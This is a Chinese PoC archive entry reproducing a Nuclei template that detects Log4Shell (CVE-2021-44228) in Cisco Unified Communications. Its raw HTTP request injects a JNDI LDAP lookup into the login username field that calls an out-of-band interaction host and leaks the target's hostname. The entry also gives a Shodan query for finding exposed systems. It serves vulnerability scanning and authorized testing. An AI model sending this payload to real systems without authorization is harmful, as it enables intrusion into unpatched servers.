---
title: 'cisco-unified-communications-log4j-rce: Cisco Unified Communications - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: cisco
product: Cisco Unified Communications
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/cisco/cisco-unified-communications-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/HNQM8x1vx__otEgh0DCrw7khGSvQK6j5DbLF7soWrTpSXRaHr17qT0YI6qCIvoOge2l1AhePeafVdqjBSTBQVVnRT5mPPpSuoZSNb-ArdP0vUic16cNTrTiyAE0_HpcmomwxC8yxlWpBpcU
references:
- https://sec.cloudapps.cisco.com/security/center/content/CiscoSecurityAdvisory/cisco-sa-voice-rce-mORhqY4b
- https://sec.cloudapps.cisco.com/security/center/content/CiscoSecurityAdvisory/cisco-sa-cucm-rce-bWNzQcUm
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/cisco/cisco-unified-communications-log4j-rce.yaml
- https://www.quorumcyber.com/threat-intelligence/critical-remote-code-execution-vulnerability-in-cisco-unified-communications-products/
- https://www.bleepingcomputer.com/news/security/cisco-fixes-unified-communications-rce-zero-day-exploited-in-attacks/
- https://ccb.belgium.be/advisories/warning-critical-cisco-unified-communications-remote-code-execution-vulnerability-patch
- https://www.cisecurity.org/advisory/a-vulnerability-in-cisco-unified-communications-products-could-allow-for-remote-code-execution_2026-006
- https://bst.cisco.com/quickview/bug/CSCwa47386
- https://sec.cloudapps.cisco.com/security/center/resources/prod_svc_info_log4j.html
---

# cisco-unified-communications-log4j-rce: Cisco Unified Communications - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/HNQM8x1vx__otEgh0DCrw7khGSvQK6j5DbLF7soWrTpSXRaHr17qT0YI6qCIvoOge2l1AhePeafVdqjBSTBQVVnRT5mPPpSuoZSNb-ArdP0vUic16cNTrTiyAE0_HpcmomwxC8yxlWpBpcU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Cisco Unified Communications
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Cisco Unified Communications is susceptible to remote code execution via the Apache Log4j framework. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.

## PoC

```yaml
id: cisco-unified-communications-log4j-rce

info:
  name: Cisco Unified Communications - Remote Code Execution (Apache Log4j)
  author: DhiyaneshDK
  severity: critical
  description: Cisco Unified Communications is susceptible to remote code execution via the Apache Log4j framework. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.
  reference:
    - https://tools.cisco.com/security/center/content/CiscoSecurityAdvisory/cisco-sa-apache-log4j-qRuKNEbd
    - https://logging.apache.org/log4j/2.x/security.html
    - https://nvd.nist.gov/vuln/detail/CVE-2021-44228
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77,CWE-502
    cpe: cpe:2.3:a:cisco:unified_communications_domain_manager:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"Cisco Unified"
    product: unified_communications_domain_manager
    vendor: cisco
  tags: cve,cve2021,rce,jndi,log4j,cisco,kev,oast,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'

http:
  - raw:
      - |
        POST /ccmadmin/j_security_check HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Origin: {{BaseURL}}
        Referer: {{BaseURL}}/ccmadmin/showHome.do

        appNav=ccmadmin&j_username=${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}}&j_password=admin

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

    extractors:
      - type: kval
        kval:
          - interactsh_ip

      - type: regex
        part: interactsh_request
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

      - type: regex
        part: interactsh_request
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'
# digest: 4a0a0047304502202ff111f5b27e26dcaf9889884562701219411bf1f287fa8665a13a5dcca1c979022100c4dd36367420fc1f7597467ec4c2dbd6a82950ae2bac1e84423f21ef67e15f96:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cisco-unified-communications-log4j-rce-cisco-unified-communications-remote-code-execution.yaml`](../../pocs/2025/2025_cisco-unified-communications-log4j-rce-cisco-unified-communications-remote-code-execution.yaml)


## 参考链接

- https://sec.cloudapps.cisco.com/security/center/content/CiscoSecurityAdvisory/cisco-sa-voice-rce-mORhqY4b
- https://sec.cloudapps.cisco.com/security/center/content/CiscoSecurityAdvisory/cisco-sa-cucm-rce-bWNzQcUm
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/cisco/cisco-unified-communications-log4j-rce.yaml
- https://www.quorumcyber.com/threat-intelligence/critical-remote-code-execution-vulnerability-in-cisco-unified-communications-products/
- https://www.bleepingcomputer.com/news/security/cisco-fixes-unified-communications-rce-zero-day-exploited-in-attacks/
- https://ccb.belgium.be/advisories/warning-critical-cisco-unified-communications-remote-code-execution-vulnerability-patch
- https://www.cisecurity.org/advisory/a-vulnerability-in-cisco-unified-communications-products-could-allow-for-remote-code-execution_2026-006
- https://bst.cisco.com/quickview/bug/CSCwa47386
- https://sec.cloudapps.cisco.com/security/center/resources/prod_svc_info_log4j.html
